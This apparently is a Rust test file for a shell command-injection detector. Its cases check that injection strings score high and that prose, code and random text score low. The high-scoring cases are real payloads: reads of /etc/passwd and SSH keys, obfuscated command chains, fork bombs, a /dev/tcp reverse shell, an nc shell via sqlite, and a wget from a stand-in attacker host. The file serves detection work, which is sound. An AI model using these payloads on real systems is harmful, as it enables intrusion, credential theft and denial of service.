//! Where a command stands and what counts: chains, redirections, fork bombs, prose,
//! the shell grammar, appended command lines, bare and short commands.

use super::*;

#[test]
fn chained_commands_with_arguments_score_high() {
    let s = Shell::new();
    for v in [
        ";cp /var/log/apache2/error.log evil.php",
        "cd /;cd etc;column passwd",
        ";c89 -wrapper sh,-c,id .",
        ";chmod +x evil.php",
        ";find /etc -name passwd -exec cat {} +",
        "a;{cat,/etc/passwd}",
        "x|c$()at /et$@c/pa[s]swd",
        "x;cat${ifs}/etc/passwd",
        // three bare commands in a row
        "x;id;whoami;uname",
    ] {
        assert!(score(&s, v) >= 7.0, "{v}: {:?}", s.scan(v));
    }
}

#[test]
fn here_strings_redirections_and_substitutions_score_high() {
    let s = Shell::new();
    for v in [
        ";`cat<<<ifconfig`",
        ";`cat<<< sh -c whoami`",
        ";gcc10.1<<<void main(){}",
        ";irb<<<1 2",
        "cat<<<ifconfig | sh #",
        "time whoami | sh #",
        "x;cat</etc/passwd",
        "x|`id>/tmp/x`",
        // a substitution glued to the one word a field holds builds that argument
        "127.0.0.1`pwd`",
        "example.com`ls -la /var/www` #",
        "42`h''ostname` &",
    ] {
        assert!(score(&s, v) >= 7.0, "{v}: {:?}", s.scan(v));
    }
    // a code span after a separator and a space is Markdown, a `#` after a word is not
    // a comment, and `<` between words is a comparison; a template literal glued to a
    // tag inside code, or a code span inside text, is no argument a field holds
    for v in [
        "first step; `cat notes.txt` shows it",
        "const a = html`<b>${x}</b>`, b = css`display: flex`;",
        "v2.1`ls` lists files",
        "see notes.txt`cat x`, then",
        // random characters (an ad server's cookie) with a backtick after the first word
        "hv7r!t3w@b5/qe@`ss)kd8*m~y`x1n",
        "k3x9`ss)f2*q`j]z",
        "if x<y and y>z then x<z",
        "issue #42; see the bug",
        "a<b, b<c: so a<c",
    ] {
        assert!(score(&s, v) < 7.0, "{v}: {:?}", s.scan(v));
    }
}

#[test]
fn fork_bombs_and_sqlite_shell_lines_score_high() {
    let s = Shell::new();
    for v in [
        ":(){ :|:& };:",
        ":(){:|:&};:",
        "f(){ f|f& };f",
        ".(){ .|.& };.",
        "test() { test | test & } test",
        "f(){ f & f; };f",
        "f(){ f() | f(); }; f",
        "myfunc(){ myfunc|myfunc& };myfunc",
        ";\n.shell nc 10.10.10.1 6666 -e sh",
        "1;.system rm -rf /tmp/x",
    ] {
        assert!(score(&s, v) >= 7.0, "{v}: {:?}", s.scan(v));
    }
    for v in [
        "function fib(){ return fib(n-1) + fib(n-2) }",
        "function has(){ return has(a) || has(b) }",
        "function f(){ return f(x) | f(y) }",
        "f(){ return f() && g() }",
        "() => { return 1 }",
        "call it (){ like this }",
        "see the .shell file; it is hidden",
    ] {
        assert!(score(&s, v) < 7.0, "{v}: {:?}", s.scan(v));
    }
}

#[test]
fn prose_and_bare_words_stay_low() {
    let s = Shell::new();
    for v in [
        "hello; find attached the report",
        "i like cat videos",
        "tom & jerry",
        "rock|paper|scissors",
        "sort by date",
        "if you want, (call me)",
        "for each item in (list) we do nothing",
        "see /about for more",
        "rm -rf is dangerous, don't run it",
        "entering the `ls` command in your shell:",
        "yacybot (/global; amd64 linux 3.12.1; java 1.7.0_65; europe/en) http://yacy.net/bot.html",
        "busybox -c \"echo hi\"",
        "cat and dog; echo of the past | more",
        "top dogs; watch the game | more news later",
    ] {
        assert!(score(&s, v) < 7.0, "{v}: {:?}", s.scan(v));
    }
}

#[test]
fn commands_start_where_the_shell_grammar_starts_them() {
    let s = Shell::new();
    // subshells, groups, substitutions and quoted calls in a command's arguments
    for v in [
        ";(id)",
        ";{ id; }",
        ";$(id)",
        "x&&(cat /etc/passwd)",
        "x;{ cat /etc/passwd; }",
        "x;echo $(cat /etc/passwd)",
        "x|python -c \"print('a')\"",
        "x\nuname -a\n",
        "x\n  cat /etc/passwd\n",
    ] {
        assert!(score(&s, v) >= 7.0, "{v}: {:?}", s.scan(v));
    }
    // GraphQL selections (one field a line, braces and arguments around them), code
    // with calls, and words in parentheses: no shell reads a command there
    for v in [
        "query Order($id: ID!) {\n  order(id: $id) {\n    id\n    date\n    node {\n      id\n      time\n    }\n  }\n}",
        "{\n  viewer {\n    id\n    login\n  }\n}",
        "query { links { id date } }",
        "mutation { save(input: {id: 3, at: \"now\"}) { id } }",
        "print(len(x)); id(y)",
        "f(x) | g(y) & h(z)",
        "a | b (id) & c",
        "items:\nid\nname\ndate\nsize\n",
    ] {
        assert!(score(&s, v) < 7.0, "{v}: {:?}", s.scan(v));
    }
}

#[test]
fn command_words_and_arguments_are_written_as_a_shell_reads_them() {
    let s = Shell::new();
    for v in [
        "x; ls -la /tmp",
        "x; cat < /etc/passwd",
        "x;cat ~/.ssh/id_rsa",
        "x; echo $HOME",
        "x;id>/tmp/x",
        "x;id 2>&1",
        "x;python3.10 -c id",
        "x;/usr/bin/id -u",
        "x;wget http://evil.example/x",
    ] {
        assert!(score(&s, v) >= 7.0, "{v}: {:?}", s.scan(v));
    }
    // A JavaScript stack trace (`at <anonymous>`, `at <inline>:1:2`), and text with
    // punctuation all through it: what ends in a command's name is not a command
    // word (`a,]r:n/as`), nor is a short name with a version (`w.5`, `sh9`), and
    // `<s{b^t` redirects to no file anyone names.
    for v in [
        "TypeError: a is undefined\n    at render (<anonymous>:12:34)\n    at <inline>:485:17374\n    at w (app.js:1:200)",
        "q#;a,]r:n/as -x|k%b(6,/nl&8|w.5 3|sh9 ;z;ls <s{b^t",
        "x;cat -q#! /x9{z}",
    ] {
        assert!(score(&s, v) < 7.0, "{v}: {:?}", s.scan(v));
    }
}

#[test]
fn a_command_line_appended_to_a_field_value_scores_high() {
    let s = Shell::new();
    // the whole value: a separator, or the one word a field holds and a separator,
    // then one command line to the end
    for v in [
        "| dir",
        "& pwd",
        "| sleep 5",
        "& sleep 10",
        "\nwhoami",
        "127.0.0.1;pwd",
        "127.0.0.1|netstat",
        "127.0.0.1&&uname",
        "127.0.0.1\nid",
        "127.0.0.1\r\nwhoami\n",
        "example.com\nuname",
        "example.com&sleep 5",
        "photo.jpg&net view",
        "image.jpg&dsquery user",
    ] {
        assert!(score(&s, v) >= 7.0, "{v}: {:?}", s.scan(v));
    }
    // English words on the command list, table rows, lists of words, query strings,
    // two-letter fields, and a command line inside text
    for v in [
        "| more",
        "& more",
        "shoes, bags & more",
        "| top",
        "| pwd |",
        "| id | name |",
        "name\nid",
        "items:\nid\nname",
        "1.2\ndate",
        "v1.2|date",
        "host|ip",
        "10|ps",
        "a=1&pwd",
        "brand|dir|size",
        "eat; sleep 8; repeat",
        "version 1.2; sleep 5 then retry",
    ] {
        assert!(score(&s, v) < 7.0, "{v}: {:?}", s.scan(v));
    }
}

#[test]
fn bare_and_short_commands_count_where_they_run_to_an_end() {
    let s = Shell::new();
    for v in [
        "x|cat /etc/passwd|base64",
        "a;(sh)0>/dev/tcp/10.0.0.1/4444",
        ";w",
        "x;id;whoami;uname",
        "x; id; uname -a",
        // with arguments: at the end, or naming a system directory anywhere
        "x;id>/tmp/x",
        "127.0.0.1|ps>x",
        "x;cd /tmp;y",
        "k3;ls -la /var/www|q9",
    ] {
        assert!(score(&s, v) >= 7.0, "{v}: {:?}", s.scan(v));
    }
    // fields of delimited lists and beacons piped into words that are no commands,
    // and short names between punctuation in random text, bare, glued to a
    // redirection of whatever follows, with a flag, split by quotes, or last in a
    // subshell they are not the whole of
    for v in [
        "z]p;(q9;w<l+c%m)e5|k",
        "k3&(x7;w)o4]j",
        "color|cat|size",
        "shop.example|cc|tabs|cart",
        "$a=1|1|_load_|-|1700000000000|fetch|9|rm|x|svn|2|fetch|_load_",
        "k3;w&q9|ab x7;df@z|nl{;pr 5&ul|q",
        "k3;w>j|q9[a]e",
        "z]p;ps>ycc&x~4",
        "u!;w u-~f>ql@tf9z|a,k",
        "q;cd +kkjsdx&f;ep",
        "q\"z9;\"w\"\"&t5eu*nf",
    ] {
        assert!(score(&s, v) < 7.0, "{v}: {:?}", s.scan(v));
    }
}
